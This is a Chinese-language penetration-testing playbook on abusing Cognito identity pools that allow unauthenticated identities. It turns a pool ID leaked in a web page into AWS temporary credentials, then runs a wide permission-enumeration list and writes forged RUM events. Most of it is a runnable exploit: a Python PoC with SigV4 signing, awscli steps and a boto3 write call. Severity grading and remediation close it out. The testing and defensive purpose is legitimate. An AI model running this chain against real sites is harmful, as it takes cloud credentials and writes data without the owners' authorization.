# Cognito 身份池匿名换 AWS 临时凭据 + 权限梯度判定

## 0. 这条链是什么

很多前端站点（Next.js 白标、SPA）把运行时配置内联进 HTML 或 bundle，其中常见：

```js
identity_pool_id: "us-east-2:xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
guest_role_arn:   "arn:aws:iam::<ACCOUNT_ID>:role/<GUEST_ROLE_NAME>"
app_monitor_id:   "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
aws_region:       "us-east-2"
```

Cognito 身份池如果允许「未认证身份（unauthenticated identities）」，则**任何人**只需池 ID 即可：

```
GetId                    → 建一个匿名 IdentityId（无需任何凭据）
GetCredentialsForIdentity → 用 IdentityId 换该池 guest 角色的 STS 临时凭据
```

拿到的是真实 AWS 凭据（ASIA… 前缀 + SessionToken），权限完全由 guest 角色的 IAM 策略决定。
所以正确做法是：**拿到凭据后立刻做权限梯度矩阵**，而不是假定"有凭据=高危"。

> 配置泄露面本身（`window['__ENV']` / `/auth/error`）另见 KB 条目
> `lenk-nextjs-auth-error-inline-env-unauth-tenant-map-leak`；本条只讲从这些字段走到
> AWS 凭据、并把权限边界测清楚的完整动作序列。

## 1. 前置条件

- 能访问公网 HTTPS；**无需账号 / Cookie / token / API key**
- 已知 `IdentityPoolId`（region 前缀必须与池所在 region 一致）
- Python3 + requests（或 boto3）；本机挂代理时务必 `trust_env=False` / `--noproxy '*'`
- 只做只读与「空 body 写探针」；确需证明真实写权限时，最多写 1–2 条自控合成事件

## 2. 完整链路（可直接跑）

```python
#!/usr/bin/env python3
# 用法: python3 poc.py <REGION> <IDENTITY_POOL_ID> [APP_MONITOR_ID]
# 依赖: pip install requests
import sys, hmac, hashlib, datetime
import requests

S = requests.Session()
S.trust_env = False                      # 不走系统代理


def hmac256(key, msg):
    return hmac.new(key, msg.encode(), hashlib.sha256).digest()


def sigv4(method, url, service, region, body, ak, sk, token, ctype):
    """最小可用 SigV4（含 x-amz-security-token / x-amz-content-sha256）。"""
    u = requests.utils.urlparse(url)
    host, path = u.netloc, (u.path or "/")
    now = datetime.datetime.utcnow()
    amzdate, ds = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    ph = hashlib.sha256(body.encode()).hexdigest()
    h = {"host": host, "content-type": ctype, "x-amz-date": amzdate,
         "x-amz-security-token": token, "x-amz-content-sha256": ph}
    sh = ";".join(sorted(h))
    ch = "".join("%s:%s\n" % (k, h[k]) for k in sorted(h))
    cr = "\n".join([method, path, "", ch, sh, ph])
    scope = "%s/%s/%s/aws4_request" % (ds, region, service)
    sts = "\n".join(["AWS4-HMAC-SHA256", amzdate, scope,
                     hashlib.sha256(cr.encode()).hexdigest()])
    k = hmac256(("AWS4" + sk).encode(), ds)
    for part in (region, service, "aws4_request"):
        k = hmac256(k, part)
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    h["authorization"] = ("AWS4-HMAC-SHA256 Credential=%s/%s, "
                          "SignedHeaders=%s, Signature=%s" % (ak, scope, sh, sig))
    return h


region = sys.argv[1]
pool   = sys.argv[2]
monitor = sys.argv[3] if len(sys.argv) > 3 else None
EP = "https://cognito-identity.%s.amazonaws.com/" % region
HDR = {"Content-Type": "application/x-amz-json-1.1"}

# --- 1) 匿名建身份 ---
r = S.post(EP, headers=dict(HDR, **{"X-Amz-Target": "AWSCognitoIdentityService.GetId"}),
           json={"IdentityPoolId": pool}, timeout=20)
print("[GetId]", r.status_code, r.text[:300])
ident = r.json()["IdentityId"]           # us-east-2:xxxx

# --- 2) 换临时凭据 ---
r = S.post(EP, headers=dict(HDR, **{"X-Amz-Target":
           "AWSCognitoIdentityService.GetCredentialsForIdentity"}),
           json={"IdentityId": ident}, timeout=20)
print("[GetCredentialsForIdentity]", r.status_code, r.text[:300])
c = r.json()["Credentials"]
ak, sk, tok = c["AccessKeyId"], c["SecretKey"], c["SessionToken"]

# --- 3) 验凭据归属 ---
url = "https://sts.%s.amazonaws.com/" % region
body = "Action=GetCallerIdentity&Version=2011-06-15"
r = S.post(url, data=body, timeout=20, headers=sigv4(
    "POST", url, "sts", region, body, ak, sk, tok,
    "application/x-www-form-urlencoded"))
print("[STS GetCallerIdentity]", r.status_code, r.text[:400])

# --- 4) RUM 写权限探针（空 body，只触发参数校验，不写事件）---
if monitor:
    url = "https://dataplane.rum.%s.amazonaws.com/appmonitors/%s/" % (region, monitor)
    r = S.post(url, data="{}", timeout=20, headers=sigv4(
        "POST", url, "rum", region, "{}", ak, sk, tok, "application/json"))
    print("[RUM PutRumEvents probe]", r.status_code, r.text[:400])
    # 400 validation errors  => 鉴权已过，角色有 rum:PutRumEvents
    # 403 AccessDenied       => 角色无此权限
```

手写 SigV4 不想自己写时，直接用 awscli 做前两步：

```bash
aws cognito-identity get-id --identity-pool-id <POOL> --region <REGION>
aws cognito-identity get-credentials-for-identity \
    --identity-id <IDENTITY_ID> --region <REGION>
export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity
```

（RUM 数据面 PutRumEvents 没有现成 CLI 子命令，用 boto3 或上面的脚本发。）

### 2.1 boto3 真实写入（需要"有写权限"的铁证时）

```python
import boto3, uuid
c = ...  # 前两步由 boto3 的 cognito-identity 客户端取回
r = boto3.client("rum", region_name=region,
                 aws_access_key_id=ak, aws_secret_access_key=sk,
                 aws_session_token=tok)
resp = r.put_rum_events(
    Id=APP_MONITOR_ID,
    AppMonitorDetails={"id": APP_MONITOR_ID, "name": "<monitor-name>", "version": "1.0.0"},
    UserDetails={"userId": str(uuid.uuid4()), "sessionId": str(uuid.uuid4())},
    BatchId=str(uuid.uuid4()),
    RumEvents=[{
        "id": str(uuid.uuid4()),
        "timestamp": "2026-01-01T00:00:00Z",     # 用明显非业务时间戳
        "type": "com.amazon.rum.session_start_event",
        "details": "{}",
        "metadata": '{"version":"1.0.0"}',
    }],
)
print(resp["ResponseMetadata"])   # HTTPStatusCode 200 + RequestId = 真实写入
```

务必随后做阴性对照（见第 4 节），否则无法排除"监控端只是接受了请求"。

## 3. 判据

| 步骤 | 成立判据 | 说明 |
|---|---|---|
| GetId | HTTP 200 且返回 `{"IdentityId":"<region>:<uuid>"}` | 池允许匿名建身份 |
| GetCredentialsForIdentity | HTTP 200 且 `Credentials.AccessKeyId` 以 `ASIA` 开头 | 匿名身份可换真实 STS 凭据 |
| STS GetCallerIdentity | HTTP 200，`<Arn>` 形如 `arn:aws:sts::<ACCOUNT>:assumed-role/<GUEST_ROLE>/CognitoIdentityCredentials` | 凭据有效，且确认归属账户与角色名（与泄露的 guest_role_arn 对得上） |
| 写类探针（空 body） | HTTP 400「validation errors detected」而不是 403 | **鉴权已通过**，停在参数校验层 ⇒ 角色有此写权限 |
| 写类探针（空 body） | HTTP 403 `AccessDenied` / `not authorized to perform` | 角色无该权限 |
| 真实写入 | HTTP 200 + `ResponseMetadata.RequestId` | 真实写权限；必须再配阴性对照 |
| 阴性对照 | 换随机资源 ID / 换 region → 403 `AccessDeniedException` | 证明权限是"单资源、单区域"绑定的 |

**关键判读**：AWS API 的 400 参数校验发生在鉴权之后、业务之前。看到
`Value null at 'rumEvents' failed to satisfy constraint` 这类报错，说明请求已通过
IAM 授权，只是 body 不合法 —— 这是"有权限"的证据，且无副作用。

## 4. 权限梯度矩阵（拿到凭据后按序打，登记正/负结果）

只读、无副作用；每条打印 HTTP 码 + 错误文本里的 action 名即可定性：

```
sts:GetCallerIdentity                # 基线，必然 200
s3:ListAllMyBuckets                  # 若 403 → 无 S3 面
s3:GetBucketLocation / ListObjectsV2 # 对泄露的 bucket 名逐个试 HEAD / ?location / ?list-type=2
apigateway:GET (get-rest-apis)       # 若 200 → 列出内部 API 面
cognito-idp:ListUserPools            # 若 200 → 用户池面
cognito-identity:ListIdentities      # 若 200 → 可枚举其他匿名身份
cognito-identity:GetIdentityPoolRoles / DescribeIdentityPool
iam:ListRoles / GetRole / ListRolePolicies / ListUsers / GetAccountSummary
dynamodb:ListTables / lambda:ListFunctions / sns:ListTopics / sqs:ListQueues
ssm:DescribeParameters / ListDocuments
ec2:DescribeInstances / DescribeSecurityGroups 等 Describe*
cloudwatch:DescribeAlarms / PutMetricData ; logs:DescribeLogGroups
kms:ListKeys / ListAliases ; secretsmanager:ListSecrets
ses:ListIdentities / GetSendQuota
cloudformation:ListStacks ; ecr:DescribeRepositories ; ecs:ListClusters
rds:DescribeDBInstances ; elasticache:DescribeCacheClusters ; route53:ListHostedZones
sts:AssumeRole / GetFederationToken  # 对候选 ARN（staging/dev/自身/OrganizationAccountAccessRole）
```

### 4.1 实测结果（同形目标，两轮独立复核）

除**单一 AppMonitor 的 `rum:PutRumEvents`** 外，其余全部 403，错误文本统一为
`... is not authorized to perform: <action> ... because no identity-based policy allows the <action> action`。
即：**权限梯度止于监控数据写入**，不涉及业务数据读取、不出账户、不提权。

阴性对照同样穷尽：

- 同一 body 换随机 AppMonitor UUID → 403 `AccessDeniedException: Caller principal does not have permissions for that resource.`
- 同一 AppMonitor 打到另一个 region（us-east-1）→ 同样 403
- 空 `RumEvents` → 400 `ValidationException: Invalid RumEvents size. Valid size is in range [1, 100]`
  （这是业务校验层，反过来再次证明鉴权已通过）

## 5. 影响与定级

- 直接后果：匿名者可向该 AppMonitor 写入伪造的 RUM 事件（污染/伪造前端性能与错误监控数据），
  或按其数据结构投递垃圾事件。**不构成业务数据泄露，也不构成控制权**。
- 定级：中危（真实云凭据外泄 + 有限写权限）；若矩阵中发现 S3 读写 / API Gateway 部署 /
  AssumeRole 成功，则升级处理。
- 报告口径：务必同时给出"400 校验错误 vs 403"的对照、"200 真实写入"的回显、
  以及"随机资源/跨 region 403"的阴性对照，否则容易被误读成"无权"或"已控制"。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `GetCredentialsForIdentity` 400 `NotAuthorizedException: Unauthenticated access is not enabled` | 池关闭了 guest 身份 | 链路死，转影子身份/用户池方向 |
| 400 `ResourceNotFoundException` / `InvalidIdentityPoolIdException` | 池 ID 写错或 region 前缀不匹配 | 池 ID 前段（如 `us-east-2:`）必须等于调用 region |
| GetId 200 但 Credentials 里没有 SecretKey | 只返回了 IdentityId | 检查 X-Amz-Target 拼写与 Content-Type `application/x-amz-json-1.1` |
| STS 403 `InvalidClientTokenId` | 临时凭据过期（默认 1h）或 SessionToken 没带 | 重新 GetCredentialsForIdentity |
| STS 403 `SignatureDoesNotMatch` | SigV4 实现错（host 与实际请求不一致 / 少签了 content-type 或 x-amz-content-sha256） | 先用 awscli 交叉验证一份 |
| RUM 403 `AccessDenied` | 角色无 `rum:PutRumEvents` | 只报"凭据获取"，别写成写权限 |
| RUM 400 但报的是别的字段（如 `rumEvents` 格式、`appMonitorDetails`） | 仍属鉴权通过 | 记录"鉴权通过"；要写就补全 body 再单发 1–2 条 |
| RUM 200 但换随机 monitor 也 200 | 资源级授权未生效（策略用了 `*`） | 这属于更高危，重测并升级定级 |
| 拿到代理页 200 / 假 404 | 本机代理污染 | `trust_env=False` / `--noproxy '*'`，核对响应头 |

## 7. 修复建议

- Cognito 身份池关闭「未认证身份」；确需 guest 时把角色策略收敛到最小（只读必要资源）；
- 不要把 `IdentityPoolId` + `guest_role_arn` + `app_monitor_id` 内联进匿名可渲染页面；
- 给 RUM 数据面加来源/配额约束，并对异常事件量告警；
- 定期用 IAM Access Analyzer 检查 guest 角色的实际可达 action 集。